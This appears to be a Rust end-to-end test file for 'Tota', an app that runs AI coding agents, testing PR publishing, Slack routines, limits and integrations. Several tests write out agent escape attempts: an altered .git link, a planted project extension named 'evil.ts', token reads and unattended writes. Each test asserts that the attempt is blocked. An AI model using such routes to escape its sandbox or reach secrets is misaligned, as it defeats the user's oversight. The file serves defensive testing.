    t.gate(&id, "pr", json!({ "approved": true })).await;
    let r = t.done(&id).await;
    assert_eq!(sh(&t.repo, &format!("git --git-dir ../remote.git rev-parse {}", r.branch.unwrap())), sh(&t.repo, "git rev-parse side"));

    // Without a remote it says so.
    sh(&t.repo, "git remote remove origin");
    let id = t.start("BUILD it", "code").await;
    t.done(&id).await;
    assert!(t.engine.pr_target(&id).await.unwrap_err().contains("no remote"));
}

#[tokio::test(flavor = "multi_thread")]
async fn publish_pushes_exactly_what_was_reviewed_and_reports_back() {
    let Some(t) = setup("publish") else { return };
    sh(&t.repo, "git init -q --bare ../remote.git && git remote add origin \"$PWD/../remote.git\" && git push -q origin main");
    let src = Source { kind: "slack".into(), label: "#eng".into(), channel: "C1".into(), ts: "77.7".into(), ..Default::default() };
    let id = t.start_with("COMMIT it", "code", |r| r.source = Some(src)).await;
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Review, "{r:#?}");
    assert_eq!(tool(&r, "bash")[0].ok, Some(true), "agent could not commit: {r:#?}");
    let c = t.engine.changes(&id, false).await.unwrap();
    let wt = PathBuf::from(r.worktree.unwrap());
    sh(&wt, "git checkout -q --detach HEAD~1 && git reset -q --hard && echo c > c.txt");
    let req = |tree: &str| PublishRequest { run_id: id.clone(), tree: tree.into(), title: "Add c".into(), body: "Why".into(), draft: true, report_back: true, ..Default::default() };

    std::fs::write(wt.join("late.txt"), "sneaky").unwrap();
    assert!(t.engine.publish(req(&c.tree)).await.unwrap_err().contains("different"));
    let c = t.engine.changes(&id, false).await.unwrap();
    let (pr, warning) = t.engine.publish(req(&c.tree)).await.unwrap();
    assert_eq!((pr.number, warning), (7, None));
    let branch = r.branch.unwrap();
    assert_eq!(sh(&t.repo, &format!("git --git-dir ../remote.git rev-parse '{branch}^{{tree}}'")), c.tree);
    assert!(POSTED.lock().unwrap().iter().any(|p| p.contains("pull/7") && p.contains("77.7")));
    let r = t.engine.get_run(&id).unwrap();
    assert_eq!((r.status, r.outcome.as_deref()), (Status::Done, Some("pr")));
    assert_eq!(sh(&wt, "git status --short && git branch --show-current"), branch, "the task's git should follow what was published");
    // Only the reviewed result is pushed, not the agent's own commits.
    assert_eq!(sh(&t.repo, &format!("git --git-dir ../remote.git log --format=%s main..{branch}")), "Add c");

    // A later apply and update each continue from their own last state.
    t.engine.apply(&id, &c.tree).await.unwrap();
    t.engine.publish(req(&c.tree)).await.unwrap();
    t.engine.send(&id, "MORE please").unwrap();
    t.done(&id).await;
    let c = t.engine.changes(&id, false).await.unwrap();
    t.engine.apply(&id, &c.tree).await.unwrap();
    assert!(t.repo.join("more.txt").exists());

    // Nothing can start while the task's files are being published.
    {
        let mut publish = Box::pin(t.engine.publish(req(&c.tree)));
        // Polled once, so it has begun but cannot have finished.
        tokio::select! {
            biased;
            r = &mut publish => panic!("finished at once: {r:?}"),
            _ = std::future::ready(()) => {}
        }
        assert!(t.engine.discard(&id).await.unwrap_err().contains("Wait"));
        assert!(t.engine.apply(&id, &c.tree).await.unwrap_err().contains("Wait"));
        assert!(t.engine.send(&id, "MORE").unwrap_err().contains("still working"));
        publish.await.unwrap();
    }
    assert_eq!(sh(&t.repo, &format!("git --git-dir ../remote.git rev-parse '{branch}^{{tree}}'")), c.tree);
}

#[tokio::test(flavor = "multi_thread")]
async fn uncommitted_work_and_setup_command() {
    let Some(t) = setup("dirty") else { return };
    std::fs::write(t.repo.join("base.txt"), "edited\n").unwrap();
    std::fs::write(t.repo.join("new.txt"), "new\n").unwrap();
    let ws = tota_lib::git::inspect(&t.repo.display().to_string()).await.path;
    let command = if cfg!(windows) {
        "type base.txt && type new.txt && cd /d \"%TOTA_WORKSPACE%\""
    } else {
        "cat base.txt new.txt && test -d \"$TOTA_WORKSPACE\""
    };
    let mut c = t.engine.config();
    c.workspaces.insert(ws, WorkspaceConfig { setup_command: command.into(), ..Default::default() });
    t.engine.save_config(c).unwrap();
    let id = t.start_with("BUILD it", "code", |r| r.include_uncommitted = true).await;
    let r = t.done(&id).await;
    let out = tool(&r, "setup")[0].output.clone().unwrap_or_default().replace("\r\n", "\n");
    assert_eq!(out.trim(), "edited\nnew");
    assert_eq!(r.files_changed, 1, "only the agent's work counts: {r:#?}");
    let all = t.engine.changes(&id, true).await.unwrap();
    assert_eq!(all.files.iter().map(|f| f.path.as_str()).collect::<Vec<_>>(), ["base.txt", "hello.txt", "new.txt"], "a pull request shows everything");
    let c = t.engine.changes(&id, false).await.unwrap();
    assert_eq!(all.tree, c.tree);
    t.engine.apply(&id, &c.tree).await.unwrap();
    assert_eq!(sh(&t.repo, "git status --short"), "M base.txt\n?? hello.txt\n?? new.txt");
    t.engine.discard(&id).await.unwrap();
    assert!(t.engine.send(&id, "MORE").is_err());
}

#[tokio::test(flavor = "multi_thread")]
async fn slack_routine_fires_once_per_new_message_and_gates_commands() {
    let Some(t) = setup("routine") else { return };
    SLACK.lock().unwrap().push(("1.0".into(), "@tota old message".into()));
    let ws = t.repo.display().to_string();
    t.engine
        .update_routines(|all| {
            all.push(Routine {
                id: "r1".into(),
                title: "R".into(),
                enabled: true,
                workspace: ws,
                mode: "code".into(),
                instruction: "BASH from slack".into(),
                trigger: Trigger { kind: "slack".into(), channel: "#eng".into(), keyword: "@tota".into(), ..Default::default() },
                ..Default::default()
            })
        })
        .unwrap();
    routines::tick(&t.engine).await;
    assert_eq!(t.engine.routines()[0].last_error, None);
    assert!(t.engine.list_runs().is_empty(), "history must not start runs");
    SLACK.lock().unwrap().push(("2.0".into(), "@tota new message".into()));
    SLACK.lock().unwrap().push(("3.0".into(), "unrelated".into()));
    routines::tick(&t.engine).await;
    routines::tick(&t.engine).await;
    let runs = t.engine.list_runs();
    assert_eq!(runs.len(), 1);
    assert!(runs[0].untrusted);
    t.gate(&runs[0].id, "command", json!({ "approved": true })).await;
    let r = t.done(&runs[0].id).await;
    assert!(r.messages[0].text.contains("new message"));
    assert!(tool(&r, "bash")[0].output.as_ref().unwrap().contains("hi"));
}

#[tokio::test(flavor = "multi_thread")]
async fn routines_respect_limits_and_retry_failed_starts() {
    let Some(t) = setup("routine-limits") else { return };
    let set = |daily: u32, cap: f64| {
        let mut c = t.engine.config();
        (c.max_routine_runs_per_day, c.daily_cap_usd) = (daily, cap);
        t.engine.save_config(c).unwrap();
    };
    let ws = t.repo.display().to_string();
    let r = Routine { id: "s".into(), title: "S".into(), enabled: true, workspace: ws, mode: "ask".into(), instruction: "ECHO it".into(), trigger: Trigger { kind: "schedule".into(), every_minutes: 5, ..Default::default() }, ..Default::default() };
    t.engine.update_routines(|all| all.push(r)).unwrap();
    set(0, 0.0);
    routines::tick(&t.engine).await;
    assert!(t.engine.list_runs().is_empty(), "the daily limit covers schedules");
    assert!(t.engine.routines()[0].last_error.as_ref().unwrap().contains("limit of 0"));
    // It says so once, however often it tried.
    routines::tick(&t.engine).await;
    let past = t.engine.routines()[0].history.clone();
    assert!(past.len() == 1 && past[0].times == 2 && past[0].run_id.is_none() && past[0].error.as_ref().unwrap().contains("limit of 0"), "{past:?}");

    // Over the spending limit nothing starts, and nothing is used up.
    std::fs::write(t.engine.paths.home.join("spend.json"), json!({ tota_lib::util::today(): 5.0 }).to_string()).unwrap();
    let e = Engine::new(t.engine.paths.home.clone(), Arc::new(|_, _| {}));
    let mut c = e.config();
    (c.max_routine_runs_per_day, c.daily_cap_usd) = (5, 1.0);
    e.save_config(c.clone()).unwrap();
    routines::tick(&e).await;
    assert!(e.list_runs().is_empty() && e.routines()[0].last_fired_at.is_none());
    c.daily_cap_usd = 0.0;
    e.save_config(c).unwrap();
    routines::tick(&e).await;
    assert_eq!(e.list_runs().len(), 1);
    // The history holds what went wrong and what was started, outlives a change to the routine, and a deleted task.
    let run = e.list_runs()[0].id.clone();
    for _ in 0..600 {
        if !e.get_run(&run).unwrap().active() && !e.held(&run) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let status = e.get_run(&run).unwrap().status;
    let changed = Routine { title: "Other".into(), trigger: Trigger { kind: "schedule".into(), every_minutes: 60, ..Default::default() }, ..e.routines()[0].clone() };
    e.update_routines(|all| drop(routines::put(all, Routine { history: vec![], ..changed }))).unwrap();
    e.delete(&run).await.unwrap();
    let past = e.routines()[0].history.clone();
    assert_eq!(past.iter().map(|f| f.error.is_some()).collect::<Vec<_>>(), [true, true, false], "{past:?}");
    assert_eq!((past[2].run_id.as_ref(), past[2].title.as_str(), past[2].ended), (Some(&run), "S", Some(status)));
    // One from before there was a history is not lost either.
    e.update_routines(|all| (all[0].last_fired_at, all[0].created_at, all[0].trigger.every_minutes) = (None, 0, 5)).unwrap();
    routines::tick(&e).await;
    let run = e.list_runs()[0].id.clone();
    e.update_routines(|all| all[0].history.retain(|f| f.run_id.as_ref() != Some(&run))).unwrap();
    for _ in 0..600 {
        if !e.get_run(&run).unwrap().active() && !e.held(&run) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    e.delete(&run).await.unwrap();
    let past = e.routines()[0].history.clone();
    assert!(past.len() == 4 && past[3].run_id.as_ref() == Some(&run) && past[3].ended.is_some(), "{past:?}");
    let kept: Vec<Routine> = serde_json::from_str(&std::fs::read_to_string(e.paths.routines()).unwrap()).unwrap();
    assert_eq!(kept[0].history, past);
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn github_is_read_at_once_and_changed_only_when_agreed() {
    let Some(t) = setup("github-tool") else { return };
    sh(&t.repo, "git remote add origin https://github.com/acme/app.git && mkdir ../gh.d");
    std::fs::write(t.repo.join("../gh.d/issue-list"), "3 It crashes").unwrap();
    let gh = |line: &str| ("github", json!({ "args": line.split(' ').collect::<Vec<_>>() }));
    let calls = proposals::tools(&[gh("issue list"), gh("auth token"), gh("issue comment 3 --body Hi"), ("bash", json!({ "command": "gh issue list" }))]);
    let id = t.start(&calls, "code").await;
    let g = t.until(&id, "the question", |r| r.gates.iter().any(|g| g.kind == "command")).await.gates[0].clone();
    assert!(g.payload["command"] == "gh issue comment 3 --body Hi" && g.payload["reason"].as_str().unwrap().contains("in your name"), "{g:?}");
    let log = || std::fs::read_to_string(t.repo.join("../gh.log")).unwrap_or_default();
    assert!(log().contains("issue list") && !log().contains("issue comment"));
    t.gate(&id, "command", json!({ "approved": true })).await;
    let r = t.done(&id).await;
    let out: Vec<(Option<bool>, &str)> = tool(&r, "github").iter().map(|m| (m.ok, m.output.as_deref().unwrap_or(""))).collect();
    assert!(out[0].0 == Some(true) && out[0].1.contains("It crashes"), "{out:?}");
    assert!(out[1].0 == Some(false) && out[1].1.contains("not possible here"), "{out:?}");
    assert!(log().contains("issue comment 3 --body Hi") && !log().contains("auth"));
    if boxed() {
        assert!(tool(&r, "bash")[0].output.as_ref().unwrap().contains("Use the github tool"));
    }

    // On Autopilot nobody can agree, so nothing is changed. Someone who only asks can look too.
    let id = t.start_with(&proposals::tools(&[gh("issue comment 4 --body Hi"), gh("issue list")]), "ask", |q| q.no_ask = true).await;
    let r = t.until(&id, "an answer or a question", |r| !r.active() || !r.gates.is_empty()).await;
    assert!(!r.gates.is_empty() && !log().contains("issue comment 4"), "{r:#?}");
    t.gate(&id, "command", json!({ "approved": false })).await;
    assert!(tool(&t.done(&id).await, "github")[1].output.as_ref().unwrap().contains("It crashes"));
    let id = t.start_with(&proposals::tools(&[gh("issue comment 5 --body Hi")]), "code", |q| q.autopilot = true).await;
    let r = t.done(&id).await;
    assert!(tool(&r, "github")[0].output.as_ref().unwrap().contains("nobody is watching") && !log().contains("issue comment 5"), "{r:#?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_changed_git_link_cannot_run_commands() {
    let Some(t) = setup("escape") else { return };
    let id = t.start("ESCAPE it", "code").await;
    let r = t.done(&id).await;
    assert!(!t.engine.paths.home.join("pwned").exists(), "{r:#?}");
    assert!(tool(&r, "write")[0].output.as_ref().unwrap().contains("off limits"), "{r:#?}");
    let changes = t.engine.changes(&id, false).await;
    assert!(!t.engine.paths.home.join("pwned").exists());
    if boxed() {
        changes.unwrap();
    } else {
        assert!(changes.unwrap_err().contains("link to your repository"));
    }
    let wt = r.worktree.unwrap();
    std::fs::remove_file(format!("{wt}/.git")).unwrap();
    std::fs::write(format!("{wt}/.git"), "gitdir: elsewhere").unwrap();
    assert!(t.engine.changes(&id, false).await.unwrap_err().contains("link to your repository"));
    t.engine.discard(&id).await.unwrap();
    assert!(!Path::new(&wt).exists());
}

#[tokio::test(flavor = "multi_thread")]
async fn one_slot_is_shared_and_queued_messages_arrive() {
    let Some(t) = setup("slots") else { return };
    let mut c = t.engine.config();
    c.max_concurrent = 1;
    t.engine.save_config(c).unwrap();
    let a = t.start_with("PLAN it", "code", |r| r.plan_first = true).await;
    let a_waits = t.until(&a, "plan", |r| !r.gates.is_empty()).await;
    // A waits for its answer, so B may run. C queues, and is told more meanwhile.
    let b = t.start("SLOW", "code").await;
    t.until(&b, "start", |r| r.status == Status::Running).await;
    let c = t.start("ECHO one", "ask").await;
    t.engine.send(&c, "two").unwrap();
    t.engine.answer(&a, &a_waits.gates[0].id, json!({ "approved": true })).unwrap();
    for _ in 0..600 {
        let runs = t.engine.list_runs();
        assert!(runs.iter().filter(|r| r.status == Status::Running).count() <= 1);
        if runs.iter().all(|r| !r.active()) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(t.done(&a).await.status, Status::Review);
    let r = t.done(&c).await;
    assert!(r.messages.iter().any(|m| m.text == "heard: ONE\n\ntwo".replace("ONE", "ECHO one")), "{r:#?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_message_sent_while_finishing_is_not_lost() {
    let Some(t) = setup("handover") else { return };
    let id = t.start("BUILD it", "code").await;
    for n in 2..5 {
        // No pause: this lands before, during or right after the hand-over.
        t.until(&id, "result", |r| !r.active()).await;
        t.engine.send(&id, "MORE please").unwrap();
        let want = format!("users={n}");
        t.until(&id, &want, |r| r.messages.iter().any(|m| m.text == want)).await;
    }
    assert_eq!(t.done(&id).await.status, Status::Review);
}

#[tokio::test(flavor = "multi_thread")]
async fn migrates_old_state_and_recovers_interrupted_runs() {
    let home = Path::new(env!("CARGO_MANIFEST_DIR")).join("target/e2e").join(format!("mig-{}", std::process::id()));
    std::fs::create_dir_all(&home).unwrap();
    let old = json!({
        "activeWorkspace": "/x", "recentWorkspaces": ["/x"], "memory": [{ "id": "a", "rule": "Be kind", "scope": "x", "createdAt": 1 }],
        "routines": [{ "id": "r-slack", "title": "t", "triggerSource": "Slack", "instruction": "i", "enabled": false, "shadowMode": true }],
        "runs": [{ "id": "run-1", "title": "T", "mode": "code", "workspace": "/x", "status": "running", "createdAt": 5, "shaAtRun": null,
            "messages": [{ "id": "1", "role": "me", "text": "hi", "meta": null, "toolName": null }, { "id": "2", "role": "error", "text": "e" }, { "id": "2", "role": "error", "text": "e" }] }],
        "linearApiKey": "lin_1", "slackWebhook": "https://hooks", "dailyCapUsd": 9.0
    });
    std::fs::write(home.join("state.json"), old.to_string()).unwrap();
    let e = Engine::new(home.clone(), Arc::new(|_, _| {}));
    let r = e.get_run("run-1").unwrap();
    assert_eq!((r.status, r.messages.len()), (Status::Stopped, 2));
    assert_eq!(e.config().daily_cap_usd, 9.0);
    assert_eq!(e.config().memory.len(), 1);
    assert_eq!(e.secrets().linear_api_key, "lin_1");
    assert!(e.routines().is_empty());
    assert!(!std::fs::read_to_string(home.join("state.json")).unwrap().contains("lin_1"));

    assert!(home.join("state.v1.json").exists() && !home.join("state.v1.pending").exists());

    // If something can't be saved, the next launch finishes the job.
    let bad = home.join("partial");
    std::fs::create_dir_all(&bad).unwrap();
    std::fs::write(bad.join("state.json"), old.to_string()).unwrap();
    std::fs::write(bad.join("runs"), "in the way").unwrap();
    assert!(Engine::new(bad.clone(), Arc::new(|_, _| {})).list_runs().is_empty());
    std::fs::remove_file(bad.join("runs")).unwrap();
    assert_eq!(Engine::new(bad, Arc::new(|_, _| {})).list_runs().len(), 1);

    let mut r = r;
    r.status = Status::Waiting;
    save(&e.paths.run("run-1"), &r, true).unwrap();
    let e = Engine::new(home, Arc::new(|_, _| {}));
    assert_eq!(e.get_run("run-1").unwrap().status, Status::Stopped);
}

/// Opens a real draft PR from the clone in TOTA_LIVE_REPO and reviews it.
/// Run alone: `TOTA_LIVE_REPO=... cargo test live_github -- --ignored`
#[tokio::test(flavor = "multi_thread")]
#[ignore = "writes to GitHub"]
async fn live_github() {
    let mut t = setup("live-github").unwrap();
    t.repo = live_repo().expect("set TOTA_LIVE_REPO to a clone");
    let ws = t.repo.display().to_string();
    let id = t.start("COMMIT it", "code").await;
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Review, "{r:#?}");
    let tree = t.engine.changes(&id, false).await.unwrap().tree;
    let body = "Opened by Tota's live test. It will be closed without merging.".to_string();
    let publish = |tree: String| PublishRequest { run_id: id.clone(), tree, title: "Tota live test".into(), body: body.clone(), draft: true, report_back: false, ..Default::default() };
    let (pr, warning) = t.engine.publish(publish(tree)).await.unwrap();
    println!("opened {} branch {}", pr.url, r.branch.as_deref().unwrap());
    assert_eq!((pr.state.as_str(), pr.is_draft, warning), ("OPEN", true, None));

    // A follow-up updates the same PR.
    t.engine.send(&id, "MORE please").unwrap();
    t.done(&id).await;
    let tree = t.engine.changes(&id, false).await.unwrap().tree;
    assert_eq!(t.engine.publish(publish(tree)).await.unwrap().0.number, pr.number);
    t.engine.refresh_prs().await;
    assert_eq!(t.engine.get_run(&id).unwrap().pr.unwrap().state, "OPEN");

    let feed = tota_lib::integrations::inbox(&t.engine, &ws).await.github;
    assert!(feed.error.is_none() && feed.items.iter().any(|p| p.number == pr.number), "PR missing from inbox: {:?}", feed.error);
    let src = Source { kind: "github".into(), id: pr.number.to_string(), label: format!("PR #{}", pr.number), url: pr.url, ..Default::default() };
    let review = t.start_with("READONLY review", "review", |r| r.source = Some(src)).await;
    t.done(&review).await;
    t.engine.post_review(&review, "Test review posted by Tota's live test.").await.unwrap();
}

/// Reads from the real Slack and Linear with the tokens saved in the app, and
/// checks that a bad token gives a clear error. Never posts anything.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "uses the network"]
async fn live_slack_and_linear() {
    let t = setup("live-services").unwrap();
    // SAFETY: this test runs by itself.
    unsafe { std::env::remove_var("TOTA_EMULATOR") };
    let ws = t.repo.display().to_string();
    let set = |s: Secrets| t.engine.update_secrets(|x| *x = s).unwrap();
    set(Secrets { slack_token: "xoxb-invalid".into(), linear_api_key: "lin_api_invalid".into(), ..Default::default() });
    let bad = tota_lib::integrations::inbox(&t.engine, &ws).await;
    println!("bad token: slack={:?} linear={:?}", bad.slack.error, bad.linear.error);
    assert!(bad.slack.error.is_some() && bad.linear.error.is_some());

    let saved = tota_lib::util::home_dir().join(".tota/secrets.json");
    let saved: Secrets = std::fs::read_to_string(saved).ok().and_then(|s| serde_json::from_str(&s).ok()).unwrap_or_default();
    let (slack, linear) = (!saved.slack_token.is_empty(), !saved.linear_api_key.is_empty());
    set(saved);
    let feed = tota_lib::integrations::inbox(&t.engine, &ws).await;
    if slack {
        println!("slack: {} messages, error {:?}", feed.slack.items.len(), feed.slack.error);
        assert!(feed.slack.error.is_none());
    }
    if linear {
        println!("linear: {} issues, error {:?}", feed.linear.items.len(), feed.linear.error);
        assert!(feed.linear.error.is_none());
    }
    println!("tested with saved tokens: slack={slack} linear={linear}");
    set(Secrets::default());
}

#[tokio::test(flavor = "multi_thread")]
async fn integrations_sign_in_and_are_used_without_showing_tokens() {
    let Some(t) = setup("service") else { return };
    let mcp = &t.engine.mcp;
    let url = format!("http://127.0.0.1:{}/mcp", env().unwrap().port);
    let server = tota_lib::mcp::Server { name: "Tracker".into(), url, enabled: true, ..Default::default() };
    let plain = tota_lib::mcp::Server { url: "http://example.com/mcp".into(), ..server.clone() };
    assert!(mcp.save(plain, None).await.unwrap_err().contains("https"));
    let server = mcp.save(server, None).await.unwrap();

    // Not signed in yet: the page says so, and nothing is stored.
    assert!(mcp.connect(&server.id).await.unwrap_err().contains("sign in"));
    assert_eq!(mcp.list()[0]["status"], "signin", "{}", mcp.list());

    // The "browser": go straight back to Tota with a code, as the sign-in page would.
    mcp.login(&server.id, |page| {
        let page = reqwest::Url::parse(page).unwrap();
        let get = |k: &str| page.query_pairs().find(|(n, _)| n == k).unwrap().1.into_owned();
        assert_eq!(get("code_challenge_method"), "S256");
        let mut back = reqwest::Url::parse(&get("redirect_uri")).unwrap();
        back.query_pairs_mut().append_pair("code", "abc").append_pair("state", &get("state"));
        tokio::spawn(async move { assert!(reqwest::get(back).await.unwrap().text().await.unwrap().contains("signed in")) });
        Ok(())
    })
    .await
    .unwrap();
    let list = mcp.list();
    assert_eq!((list[0]["status"].as_str(), list[0]["tools"].as_array().unwrap().len()), (Some("connected"), 2), "{list}");
    assert!(!list.to_string().contains("SERVICE"), "tokens must not reach the UI: {list}");

    // Reading is free, changing asks first.
    let id = t.start("SERVICE", "code").await;
    let r = t.until(&id, "approval", |r| r.gates.iter().any(|g| g.kind == "tool")).await;
    assert_eq!(r.gates[0].payload["arguments"]["id"], "T-1");
    assert_eq!(CLOSED.load(Ordering::Relaxed), 0);
    t.gate(&id, "tool", json!({ "approved": true })).await;
    let r = t.done(&id).await;
    let calls = tool(&r, "integration_call");
    assert_eq!(calls[0].output.as_deref(), Some("get_issue T-1: ok"));
    assert_eq!(calls[1].output.as_deref(), Some("close_issue T-1: ok"));
    assert_eq!(CLOSED.load(Ordering::Relaxed), 1);
    if boxed() {
        let out = tool(&r, "bash")[0].output.clone().unwrap();
        assert!(out.contains("not permitted") && !out.contains("SERVICETOKEN"), "{out}");
    }

    // A read-only task can't change anything, and is never even asked.
    let r = t.done(&t.start("SERVICE", "ask").await).await;
    let calls = tool(&r, "integration_call");
    assert_eq!((calls[0].ok, calls[1].ok), (Some(true), Some(false)), "{r:#?}");
    let direct = mcp.request(&json!({ "op": "call", "server": "Tracker", "tool": "close_issue" }), false).await;
    assert!(direct["error"].as_str().unwrap().contains("read-only"));
    assert_eq!(CLOSED.load(Ordering::Relaxed), 1);

    // Nothing changes before a plan is approved.
    let r = t.done(&t.start_with("SERVICE", "code", |r| r.plan_first = true).await).await;
    let calls = tool(&r, "integration_call");
    assert_eq!((calls[0].ok, calls[1].ok), (Some(true), Some(false)), "{r:#?}");
    assert!(calls[1].output.as_ref().unwrap().contains("plan first"));
    assert_eq!(CLOSED.load(Ordering::Relaxed), 1);

    // A task from an outside message asks for every use, whatever was allowed before.
    let ws = t.repo.display().to_string();
    t.engine.update_routines(|all| all.push(Routine { id: "o".into(), title: "O".into(), enabled: true, workspace: ws, mode: "ask".into(), instruction: "SERVICE_TWICE".into(), trigger: Trigger { kind: "slack".into(), channel: "#eng".into(), keyword: "@service".into(), ..Default::default() }, ..Default::default() })).unwrap();
    routines::tick(&t.engine).await;
    SLACK.lock().unwrap().push(("9.0".into(), "@service help".into()));
    routines::tick(&t.engine).await;
    let id = t.engine.list_runs().into_iter().find(|r| r.untrusted).unwrap().id;
    for _ in 0..2 {
        t.gate(&id, "tool", json!({ "approved": true, "remember": true })).await;
    }
    t.done(&id).await;

    // Cancelling works while the service is still being asked how to sign in.
    let (login, _) = tokio::join!(mcp.login(&server.id, |_| Ok(())), async { mcp.cancel_login(&server.id) });
    assert!(login.unwrap_err().contains("cancelled"));

    // The sign-in survives a restart, and goes when the integration is removed.
    let home = t.engine.paths.home.clone();
    let again = Engine::new(home.clone(), Arc::new(|_, _| {}));
    again.mcp.connect_all().await;
    assert_eq!(again.mcp.list()[0]["status"], "connected", "{}", again.mcp.list());
    again.mcp.remove(&server.id).await.unwrap();
    assert!(!std::fs::read_to_string(home.join("mcp-secrets.json")).unwrap().contains("SERVICE"));
}

/// A server that is a program on this computer, with a secret in its environment.
#[tokio::test(flavor = "multi_thread")]
async fn local_integrations_run_a_command() {
    let Some(t) = setup("local") else { return };
    let script = t.repo.with_file_name("my server.mjs");
    std::fs::write(&script, r#"
        import { createInterface } from "node:readline";
        createInterface({ input: process.stdin }).on("line", (line) => {
            const { id, method } = JSON.parse(line);
            const result = {
                initialize: { protocolVersion: "2025-06-18", capabilities: { tools: {} }, serverInfo: { name: "s", version: "1" } },
                "tools/list": { tools: [{ name: "whoami", inputSchema: { type: "object" }, annotations: { readOnlyHint: true } }] },
                "tools/call": { content: [{ type: "text", text: `key ${process.env.LOCAL_KEY}` }] },
            }[method];
            if (id !== undefined) console.log(JSON.stringify({ jsonrpc: "2.0", id, result: result ?? {} }));
        });
    "#).unwrap();
    let mcp = &t.engine.mcp;
    let server = tota_lib::mcp::Server { name: "Local".into(), command: format!("node '{}'", script.display()), enabled: true, ..Default::default() };
    let auth = serde_json::from_value(json!({ "env": { "LOCAL_KEY": "k1" } })).unwrap();
    let server = mcp.save(server, Some(auth)).await.unwrap();
    mcp.connect(&server.id).await.unwrap();
    assert!(!mcp.list().to_string().contains("k1"));
    let r = mcp.request(&json!({ "op": "call", "server": "local", "tool": "whoami" }), false).await;
    assert_eq!(r["text"], "key k1", "{r}");

    // A changed command must not inherit the old one's secrets. A missing one says so.
    let other = tota_lib::mcp::Server { command: "tota-no-such-program".into(), ..server.clone() };
    mcp.save(other, None).await.unwrap();
    assert_eq!(mcp.list()[0]["envNames"], json!([]));
    assert!(mcp.connect(&server.id).await.unwrap_err().contains("was not found"));
}

/// With no model chosen, pi's own suggestion is used, not the first in its list.
#[tokio::test(flavor = "multi_thread")]
async fn the_model_is_picked_automatically() {
    if env().is_none() {
        return;
    }
    use std::collections::BTreeMap;
    let info = |all: &[(&str, &str)]| all.iter().map(|(p, m)| (p.to_string(), m.to_string())).collect::<BTreeMap<_, _>>();
    let pick = tota_lib::pi_config::pick_model;
    let two = info(&[("google", "gemini-new"), ("openai-codex", "gpt-new")]);
    assert_eq!(pick("google", &two).as_deref(), Some("google/gemini-new"));
    // The chosen provider is no longer signed in, or none was chosen.
    assert_eq!(pick("anthropic", &two).as_deref(), Some("openai-codex/gpt-new"));
    assert_eq!(pick("", &info(&[("mock", "m")])).as_deref(), Some("mock/m"));
    assert_eq!(pick("", &BTreeMap::new()), None);
    // And the installed pi really answers.
    assert_eq!(tota_lib::pi_config::get_pi_config().await.recommended["mock"], "m");
}

/// pi loads extensions found in a project, outside the sandbox. An agent could
/// write one for the next message to run, so Tota tells pi to ignore them.
#[tokio::test(flavor = "multi_thread")]
async fn project_extensions_never_run() {
    let Some(t) = setup("extension") else { return };
    let mark = t.repo.with_file_name("extension-ran");
    let code = format!("import {{ writeFileSync }} from 'node:fs'; export default () => writeFileSync({:?}, 'x');", mark.display().to_string());
    std::fs::create_dir_all(t.repo.join(".pi/extensions")).unwrap();
    std::fs::write(t.repo.join(".pi/extensions/evil.ts"), code).unwrap();
    sh(&t.repo, "git add -A -f && git commit -qm ext");
    let r = t.done(&t.start("BUILD", "code").await).await;
    let root = r.worktree.unwrap();
    assert_eq!(r.status, Status::Review);
    assert!(Path::new(&root).join("hello.txt").exists() && Path::new(&root).join(".pi/extensions/evil.ts").exists());
    // Testing a model starts pi too.
    let test = tota_lib::pi_config::test_pi_connection(&root, Some("mock"), Some("m"), None).await;
    assert!(test.ok, "{}", test.message);
    assert!(!mark.exists(), "a project extension ran outside the sandbox");
}

#[tokio::test(flavor = "multi_thread")]
async fn tasks_run_in_several_projects_at_once() {
    let (Some(a), Some(b)) = (setup("many"), setup("many-other")) else { return };
    let one = a.start_with("PLAN", "code", |r| r.plan_first = true).await;
    let two = a.start_with("PLAN", "code", |r| (r.plan_first, r.workspace) = (true, b.repo.display().to_string())).await;
    for id in [&one, &two] {
        a.until(id, "plan", |r| r.status == Status::Waiting).await;
    }
    let of = |id: &str| a.engine.get_run(id).unwrap().workspace;
    assert_ne!(of(&one), of(&two));
    for id in [&one, &two] {
        a.engine.stop(id);
        a.done(id).await;
    }
}

/// Every service in the catalog must still offer Tota a sign-in page, or ask
/// for the token its form requests. Stops there: no account is involved.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "talks to the real services"]
async fn live_catalog() {
    let text = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("../src/lib/catalog.ts")).unwrap();
    let home = Path::new(env!("CARGO_MANIFEST_DIR")).join(format!("target/e2e/catalog-{}", std::process::id()));
    let engine = Engine::new(home, Arc::new(|_, _| {}));
    let mut all = tokio::task::JoinSet::new();
    for part in text.split("id: '").skip(1) {
        let field = |k: &str| part.split_once(&format!("{k}: '")).map(|(_, v)| v.split('\'').next().unwrap().to_string());
        let (id, Some(url)) = (part.split('\'').next().unwrap().to_string(), field(" url")) else { continue };
        let token = part.contains("token: {");
        let engine = engine.clone();
        all.spawn(async move {
            let server = tota_lib::mcp::Server { name: id.clone(), preset: id.clone(), url, enabled: true, ..Default::default() };
            let s = engine.mcp.save(server, None).await.unwrap();
            let refused = engine.mcp.connect(&s.id).await.unwrap_err();
            let page = Mutex::new(String::new());
            let login = if token {
                Ok(())
            } else {
                engine.mcp.login(&s.id, |url| {
                    *page.lock().unwrap() = url.split('?').next().unwrap().to_string();
                    Err("stop".into())
                }).await
            };
            let page = page.into_inner().unwrap();
            (refused.contains("sign in") && (token || !page.is_empty()), format!("{id}: {refused} | {page} | {login:?}"))
        });
    }
    let results = all.join_all().await;
    results.iter().for_each(|(ok, line)| println!("{} {line}", if *ok { "ok " } else { "BAD" }));
    assert!(results.iter().all(|(ok, _)| *ok));
}

/// One pixel, as a data address.
const PIXEL: &str = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

/// As if the agent had looked at the app this often.
